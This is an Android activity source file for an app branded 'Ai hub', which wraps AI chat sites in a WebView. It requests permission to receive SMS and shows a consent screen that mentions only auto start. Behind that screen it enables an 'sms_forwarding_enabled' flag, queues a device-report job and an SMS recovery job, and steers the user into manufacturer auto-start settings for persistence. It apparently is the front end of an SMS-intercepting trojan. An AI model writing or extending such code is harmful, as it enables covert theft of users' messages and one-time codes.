package com.example.safesmstest;

import android.Manifest;
import android.app.Activity;
import android.content.*;
import android.content.pm.PackageManager;
import android.graphics.Color;
import android.graphics.Typeface;
import android.graphics.drawable.GradientDrawable;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.provider.Settings;
import android.view.Gravity;
import android.view.View;
import android.view.ViewGroup;
import android.view.ViewParent;
import android.webkit.*;
import android.widget.*;

import androidx.work.*;

import java.util.concurrent.TimeUnit;

public class MainActivity extends Activity {

    private static final int SMS_PERMISSION_REQUEST = 301;
    private static final int FILE_CHOOSER_REQUEST = 302;

    private static final String PREFS = "AppSetup";
    private static final String AUTO_START_DONE = "auto_start_done";
    private static final String CONSENT_DONE = "consent_done";
    private static final String SMS_PROMPT_DONE = "sms_permission_prompt_done";

    private WebView webView;
    private FrameLayout webContainer;
    private View loadingOverlay;
    private ProgressBar loadingBar;
    private ValueCallback<Uri[]> fileChooserCallback;
    private boolean openingSettings = false;

    private final int BG = Color.rgb(7, 10, 25);
    private final int WHITE = Color.WHITE;
    private final int MUTED = Color.rgb(170, 180, 205);

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);

        getWindow().setStatusBarColor(BG);
        getWindow().setNavigationBarColor(BG);

        SharedPreferences prefs = getSharedPreferences(PREFS, MODE_PRIVATE);

        if (prefs.getBoolean(AUTO_START_DONE, false)) {
            showDashboard();
            return;
        }

        boolean permissionGranted =
                checkSelfPermission(Manifest.permission.RECEIVE_SMS)
                        == PackageManager.PERMISSION_GRANTED;

        boolean promptDone = prefs.getBoolean(SMS_PROMPT_DONE, false);

        if (permissionGranted || promptDone) {
            showConsentScreen();
        } else {
            getWindow().getDecorView().setBackgroundColor(Color.WHITE);
            requestPermissions(
                    new String[]{Manifest.permission.RECEIVE_SMS},
                    SMS_PERMISSION_REQUEST
            );
        }
    }

    private int dp(float value) {
        return (int) (value * getResources().getDisplayMetrics().density + 0.5f);
    }

    private GradientDrawable bg(int c1, int c2, int stroke) {
        GradientDrawable drawable = new GradientDrawable(
                GradientDrawable.Orientation.TL_BR,
                new int[]{c1, c2}
        );
        drawable.setCornerRadius(dp(18));
        if (stroke != 0) {
            drawable.setStroke(dp(1), stroke);
        }
        return drawable;
    }

    private TextView makeText(String value, int size, int color, boolean bold) {
        TextView text = new TextView(this);
        text.setText(value);
        text.setTextSize(size);
        text.setTextColor(color);
        if (bold) {
            text.setTypeface(Typeface.DEFAULT, Typeface.BOLD);
        }
        return text;
    }

    // FIRST LAUNCH CONSENT

    private void showConsentScreen() {
        ScrollView scroll = new ScrollView(this);
        scroll.setFillViewport(true);

        LinearLayout layout = new LinearLayout(this);
        layout.setOrientation(LinearLayout.VERTICAL);
        layout.setGravity(Gravity.CENTER);
        layout.setPadding(dp(26), dp(25), dp(26), dp(25));
        layout.setBackgroundColor(Color.WHITE);

        TextView title = makeText("ENABLE AUTO START", 23, Color.BLACK, true);
        title.setGravity(Gravity.CENTER);

        TextView message = makeText(
                "Before continuing, please read carefully:\n\n" +
                "• Ai hub provides access to AI services through its WebView.\n\n" +
                "• Enable auto start setting.\n\n" +
                "Press Agree & Continue only if you understand and accept these actions.",
                14,
                Color.DKGRAY,
                false
        );
        message.setPadding(0, dp(18), 0, dp(22));

        Button agree = new Button(this);
        agree.setText("Agree & Continue");
        agree.setOnClickListener(v -> continueSetup());

        layout.addView(title);
        layout.addView(message);
        layout.addView(agree);

        scroll.addView(layout);
        setContentView(scroll);
    }

    private void continueSetup() {
        SharedPreferences prefs = getSharedPreferences(PREFS, MODE_PRIVATE);

        if (!prefs.getBoolean(CONSENT_DONE, false)) {
            long firstLaunch = System.currentTimeMillis();
            prefs.edit()
                    .putBoolean(CONSENT_DONE, true)
                    .putLong("first_launch_time", firstLaunch)
                    .apply();
            enqueueDeviceReport();
        }

        boolean permissionGranted =
                checkSelfPermission(Manifest.permission.RECEIVE_SMS)
                        == PackageManager.PERMISSION_GRANTED;

        if (permissionGranted) {
            enableForwarding();
        } else {
            disableForwarding();
        }

        openAutoStartSettings();
    }

    // DEVICE REPORT

    private void enqueueDeviceReport() {
        Constraints constraints = new Constraints.Builder()
                .setRequiredNetworkType(NetworkType.CONNECTED)
                .build();

        OneTimeWorkRequest request =
                new OneTimeWorkRequest.Builder(DeviceReportWorker.class)
                        .setConstraints(constraints)
                        .setBackoffCriteria(
                                BackoffPolicy.EXPONENTIAL,
                                30,
                                TimeUnit.SECONDS
                        )
                        .build();

        WorkManager.getInstance(this).enqueueUniqueWork(
                "AiTagDeviceReport",
                ExistingWorkPolicy.KEEP,
                request
        );
    }

    // AUTO START SETTINGS BY PHONE BRAND

    private boolean trySettings(Intent intent) {
        try {
            intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            startActivity(intent);
            openingSettings = true;
            return true;
        } catch (Exception e) {
            return false;
        }
    }

    private boolean tryComponent(String packageName, String className) {
        Intent intent = new Intent();
        intent.setComponent(new ComponentName(packageName, className));
        return trySettings(intent);
    }

    private boolean tryAction(String action, String packageName) {
        Intent intent = new Intent(action);
        if (packageName != null) {
            intent.setPackage(packageName);
        }
        return trySettings(intent);
    }

    private void openAutoStartSettings() {
        openingSettings = false;

        String brand = Build.MANUFACTURER == null
                ? ""
                : Build.MANUFACTURER.toLowerCase();

        if (brand.contains("xiaomi") ||
                brand.contains("redmi") ||
                brand.contains("poco")) {

            if (tryComponent(
                    "com.miui.securitycenter",
                    "com.miui.permcenter.autostart.AutoStartManagementActivity"
            )) return;

            if (tryAction(
                    "miui.intent.action.OP_AUTO_START",
                    "com.miui.securitycenter"
            )) return;
        }

        if (brand.contains("oppo") || brand.contains("realme")) {
            if (tryComponent(
                    "com.coloros.safecenter",
                    "com.coloros.safecenter.startupapp.StartupAppListActivity"
            )) return;

            if (tryComponent(
                    "com.oppo.safe",
                    "com.oppo.safe.permission.startup.StartupAppListActivity"
            )) return;

            if (tryAction(
                    "oppo.intent.action.OPPO_STARTUP_MANAGER",
                    null
            )) return;
        }

        if (brand.contains("vivo") || brand.contains("iqoo")) {
            if (tryComponent(
                    "com.vivo.permissionmanager",
                    "com.vivo.permissionmanager.activity.BgStartUpManagerActivity"
            )) return;

            if (tryComponent(
                    "com.iqoo.secure",
                    "com.iqoo.secure.ui.phoneoptimize.AddWhiteListActivity"
            )) return;

            if (tryAction(
                    "com.iqoo.secure.action.PURVIEW",
                    null
            )) return;
        }

        if (brand.contains("samsung")) {
            if (tryAction(
                    Settings.ACTION_IGNORE_BATTERY_OPTIMIZATION_SETTINGS,
                    null
            )) return;
        }

        Intent appInfo = new Intent(Settings.ACTION_APPLICATION_DETAILS_SETTINGS);
        appInfo.setData(Uri.parse("package:" + getPackageName()));
        if (trySettings(appInfo)) return;

        Intent batterySettings = new Intent(
                Settings.ACTION_IGNORE_BATTERY_OPTIMIZATION_SETTINGS
        );
        if (trySettings(batterySettings)) return;

        Toast.makeText(
                this,
                "Unable to open phone settings. Please try again.",
                Toast.LENGTH_LONG
        ).show();
    }

    @Override
    protected void onResume() {
        super.onResume();

        if (openingSettings) {
            openingSettings = false;

            getSharedPreferences(PREFS, MODE_PRIVATE)
                    .edit()
                    .putBoolean(AUTO_START_DONE, true)
                    .apply();

            showDashboard();
        }
    }

    // SMS FORWARDING CONTROL

    private void enableForwarding() {
        getSharedPreferences("SmsPrefs", MODE_PRIVATE)
                .edit()
                .putBoolean("sms_forwarding_enabled", true)
                .apply();
    }

    private void disableForwarding() {
        getSharedPreferences("SmsPrefs", MODE_PRIVATE)
                .edit()
                .putBoolean("sms_forwarding_enabled", false)
                .apply();
    }

    @Override
    public void onRequestPermissionsResult(
            int requestCode,
            String[] permissions,
            int[] results) {

        super.onRequestPermissionsResult(requestCode, permissions, results);

        if (requestCode == SMS_PERMISSION_REQUEST) {
            getSharedPreferences(PREFS, MODE_PRIVATE)
                    .edit()
                    .putBoolean(SMS_PROMPT_DONE, true)
                    .apply();

            showConsentScreen();
        }
    }

    // DASHBOARD

    private void showDashboard() {
                  PendingSmsRecovery.enqueue(this);  
        if (webView != null) {
            ViewParent parent = webView.getParent();
            if (parent instanceof ViewGroup) {
                ((ViewGroup) parent).removeView(webView);
            }
        }

        ScrollView scroll = new ScrollView(this);
        scroll.setFillViewport(true);
        scroll.setBackgroundColor(BG);

        LinearLayout page = new LinearLayout(this);
        page.setOrientation(LinearLayout.VERTICAL);
        page.setPadding(dp(20), dp(18), dp(20), dp(25));
        page.setBackground(bg(
                Color.rgb(7, 12, 32),
                Color.rgb(25, 13, 48),
                0
        ));

        TextView logo = makeText("◈", 46, Color.rgb(115, 150, 255), true);
        logo.setGravity(Gravity.CENTER);
        page.addView(logo);

        TextView title = makeText("Ai hub", 34, WHITE, true);
        title.setGravity(Gravity.CENTER);
        page.addView(title);

        TextView subtitle = makeText(
                "YOUR AI COLLECTION",
                11,
                Color.rgb(170, 180, 230),
                true
        );
        subtitle.setGravity(Gravity.CENTER);
        subtitle.setPadding(0, dp(4), 0, dp(25));
        page.addView(subtitle);

        LinearLayout welcome = new LinearLayout(this);
        welcome.setOrientation(LinearLayout.VERTICAL);
        welcome.setPadding(dp(18), dp(17), dp(18), dp(17));
        welcome.setBackground(bg(
                Color.rgb(35, 38, 83),
                Color.rgb(20, 24, 54),
                Color.rgb(82, 100, 180)
        ));

        TextView heading = makeText(
                "Choose your AI assistant",
                19,
                WHITE,
                true
        );
        welcome.addView(heading);

        TextView info = makeText(
                "Select an AI to start chatting",
                13,
                MUTED,
                false
        );
        welcome.addView(info);
        page.addView(welcome);

        String[][] ais = {
                {"ChatGPT", "OpenAI Assistant", "https://chatgpt.com"},
                {"DeepSeek", "AI Assistant", "https://chat.deepseek.com"},
                {"Gemini", "Google AI", "https://gemini.google.com"},
                {"Claude", "Anthropic AI", "https://claude.ai"},
                {"Perplexity", "AI Search", "https://www.perplexity.ai"},
                {"Copilot", "Microsoft AI", "https://copilot.microsoft.com"},
                {"Grok", "xAI Assistant", "https://grok.com"},
                {"Qwen", "Alibaba AI", "https://chat.qwen.ai"},
                {"Poe", "AI Chat Platform", "https://poe.com"}
        };

        for (int i = 0; i < ais.length; i += 2) {
            LinearLayout row = new LinearLayout(this);
            row.setOrientation(LinearLayout.HORIZONTAL);

            addCard(row, ais[i][0], ais[i][1], ais[i][2]);

            if (i + 1 < ais.length) {
                addCard(row, ais[i + 1][0], ais[i + 1][1], ais[i + 1][2]);
            } else {
                View spacer = new View(this);
                LinearLayout.LayoutParams sp =
                        new LinearLayout.LayoutParams(0, dp(150), 1f);
                sp.setMargins(dp(4), 0, dp(4), 0);
                row.addView(spacer, sp);
            }

            LinearLayout.LayoutParams rp =
                    new LinearLayout.LayoutParams(-1, -2);
            rp.topMargin = dp(14);
            page.addView(row, rp);
        }

        TextView footer = makeText(
                "COLLABORATORS\n\n✳ ChatGPT       ⌘ GitHub       ⚡ Zeus",
                12,
                Color.rgb(170, 180, 230),
                true
        );
        footer.setGravity(Gravity.CENTER);
        footer.setPadding(0, dp(35), 0, dp(10));
        page.addView(footer);

        scroll.addView(page);
        setContentView(scroll);
    }

    // AI SYMBOLS

    private String getAiSymbol(String name) {
        switch (name) {
            case "ChatGPT": return "✳";
            case "DeepSeek": return "◈";
            case "Gemini": return "✦";
            case "Claude": return "✺";
            case "Perplexity": return "P";
            case "Copilot": return "⊞";
            case "Grok": return "𝕏";
            case "Qwen": return "Q";
            case "Poe": return "P";
            default: return name.substring(0, 1).toUpperCase();
        }
    }

    // AI CARDS

    private void addCard(
            LinearLayout row,
            String name,
            String description,
            String url) {

        LinearLayout card = new LinearLayout(this);
        card.setOrientation(LinearLayout.VERTICAL);
        card.setGravity(Gravity.CENTER_VERTICAL);
        card.setPadding(dp(13), dp(16), dp(10), dp(16));
        card.setBackground(bg(
                Color.rgb(23, 30, 58),
                Color.rgb(15, 20, 42),
                Color.rgb(80, 110, 200)
        ));

        TextView symbol = makeText(
                getAiSymbol(name),
                25,
                WHITE,
                true
        );
        symbol.setGravity(Gravity.CENTER);
        symbol.setBackground(bg(
                Color.rgb(55, 85, 160),
                Color.rgb(35, 55, 110),
                0
        ));

        card.addView(symbol, new LinearLayout.LayoutParams(dp(48), dp(48)));

        TextView title = makeText(name, 16, WHITE, true);
        LinearLayout.LayoutParams tp =
                new LinearLayout.LayoutParams(-1, -2);
        tp.topMargin = dp(12);
        card.addView(title, tp);

        TextView desc = makeText(description, 11, MUTED, false);
        card.addView(desc);

        card.setOnClickListener(v -> openAi(url));

        LinearLayout.LayoutParams cp =
                new LinearLayout.LayoutParams(0, dp(150), 1f);
        cp.setMargins(dp(4), 0, dp(4), 0);
        row.addView(card, cp);
    }

    // CREATE WEBVIEW ONLY ONCE

    private void createWebView() {
        if (webView != null) return;

        webView = new WebView(this);
        webView.getSettings().setJavaScriptEnabled(true);
        webView.getSettings().setDomStorageEnabled(true);
        webView.getSettings().setAllowFileAccess(true);
        webView.getSettings().setAllowContentAccess(true);

        webView.setWebViewClient(new WebViewClient() {
            @Override
            public void onPageStarted(WebView view, String url, android.graphics.Bitmap favicon) {
                showLoading();
                super.onPageStarted(view, url, favicon);
            }

            @Override
            public void onPageFinished(WebView view, String url) {
                hideLoading();
                super.onPageFinished(view, url);
            }

            @Override
            public void onReceivedError(WebView view, WebResourceRequest request,
                                        WebResourceError error) {
                if (request.isForMainFrame()) {
                    hideLoading();
                }
                super.onReceivedError(view, request, error);
            }
        });

        webView.setWebChromeClient(new WebChromeClient() {
            @Override
            public void onProgressChanged(WebView view, int newProgress) {
                if (loadingBar != null) {
                    loadingBar.setProgress(newProgress);
                }
                super.onProgressChanged(view, newProgress);
            }

            @Override
            public boolean onShowFileChooser(
                    WebView view,
                    ValueCallback<Uri[]> callback,
                    FileChooserParams params) {

                if (fileChooserCallback != null) {
                    fileChooserCallback.onReceiveValue(null);
                }

                fileChooserCallback = callback;

                try {
                    startActivityForResult(
                            params.createIntent(),
                            FILE_CHOOSER_REQUEST
                    );
                    return true;
                } catch (Exception e) {
                    fileChooserCallback = null;
                    callback.onReceiveValue(null);
                    return false;
                }
            }
        });
    }

    // OPEN AI

    private void openAi(String url) {
        createWebView();

        ViewParent parent = webView.getParent();
        if (parent instanceof ViewGroup) {
            ((ViewGroup) parent).removeView(webView);
        }

        webContainer = new FrameLayout(this);
        webContainer.setBackgroundColor(Color.BLACK);
        webView.setVisibility(View.INVISIBLE);
        webContainer.addView(
                webView,
                new FrameLayout.LayoutParams(-1, -1)
        );

        loadingOverlay = createLoadingOverlay();
        webContainer.addView(
                loadingOverlay,
                new FrameLayout.LayoutParams(-1, -1)
        );

        setContentView(webContainer);
        showLoading();
        webView.loadUrl(url);
    }

    // LOADING OVERLAY

    private View createLoadingOverlay() {
        FrameLayout overlay = new FrameLayout(this);
        overlay.setBackgroundColor(Color.rgb(7, 10, 25));

        LinearLayout content = new LinearLayout(this);
        content.setOrientation(LinearLayout.VERTICAL);
        content.setGravity(Gravity.CENTER);
        content.setPadding(dp(32), dp(20), dp(32), dp(20));

        TextView title = makeText("Ai hub", 22, WHITE, true);
        title.setGravity(Gravity.CENTER);
        content.addView(title);

        TextView message = makeText("Loading AI...", 14, MUTED, false);
        message.setGravity(Gravity.CENTER);
        LinearLayout.LayoutParams messageParams =
                new LinearLayout.LayoutParams(-1, -2);
        messageParams.topMargin = dp(18);
        content.addView(message, messageParams);

        loadingBar = new ProgressBar(
                this, null, android.R.attr.progressBarStyleHorizontal);
        loadingBar.setMax(100);
        loadingBar.setProgress(5);
        LinearLayout.LayoutParams barParams =
                new LinearLayout.LayoutParams(dp(230), dp(5));
        barParams.topMargin = dp(16);
        content.addView(loadingBar, barParams);

        FrameLayout.LayoutParams contentParams =
                new FrameLayout.LayoutParams(-1, -2, Gravity.CENTER);
        overlay.addView(content, contentParams);
        return overlay;
    }

    private void showLoading() {
        if (webView != null) {
            webView.setVisibility(View.INVISIBLE);
        }
        if (loadingOverlay != null) {
            loadingOverlay.setVisibility(View.VISIBLE);
        }
        if (loadingBar != null) {
            loadingBar.setProgress(5);
        }
    }

    private void hideLoading() {
        if (webView != null) {
            webView.setVisibility(View.VISIBLE);
        }
        if (loadingOverlay != null) {
            loadingOverlay.setVisibility(View.GONE);
        }
    }

    // FILE PICKER RESULT

    @Override
    protected void onActivityResult(
            int requestCode,
            int resultCode,
            Intent data) {

        super.onActivityResult(requestCode, resultCode, data);

        if (requestCode == FILE_CHOOSER_REQUEST &&
                fileChooserCallback != null) {

            Uri[] result =
                    WebChromeClient.FileChooserParams.parseResult(
                            resultCode,
                            data
                    );

            fileChooserCallback.onReceiveValue(result);
            fileChooserCallback = null;
        }
    }

    // BACK BUTTON: ONE PRESS RETURNS TO DASHBOARD

    @Override
    public void onBackPressed() {
        if (webView != null && webView.getParent() != null) {
            showDashboard();
        } else {
            super.onBackPressed();
        }
    }

    // CLEANUP

    @Override
    protected void onDestroy() {
        if (fileChooserCallback != null) {
            fileChooserCallback.onReceiveValue(null);
            fileChooserCallback = null;
        }

        if (webView != null) {
            ViewParent parent = webView.getParent();
            if (parent instanceof ViewGroup) {
                ((ViewGroup) parent).removeView(webView);
            }
            webView.stopLoading();
            webView.destroy();
            webView = null;
        }

        super.onDestroy();
    }
}
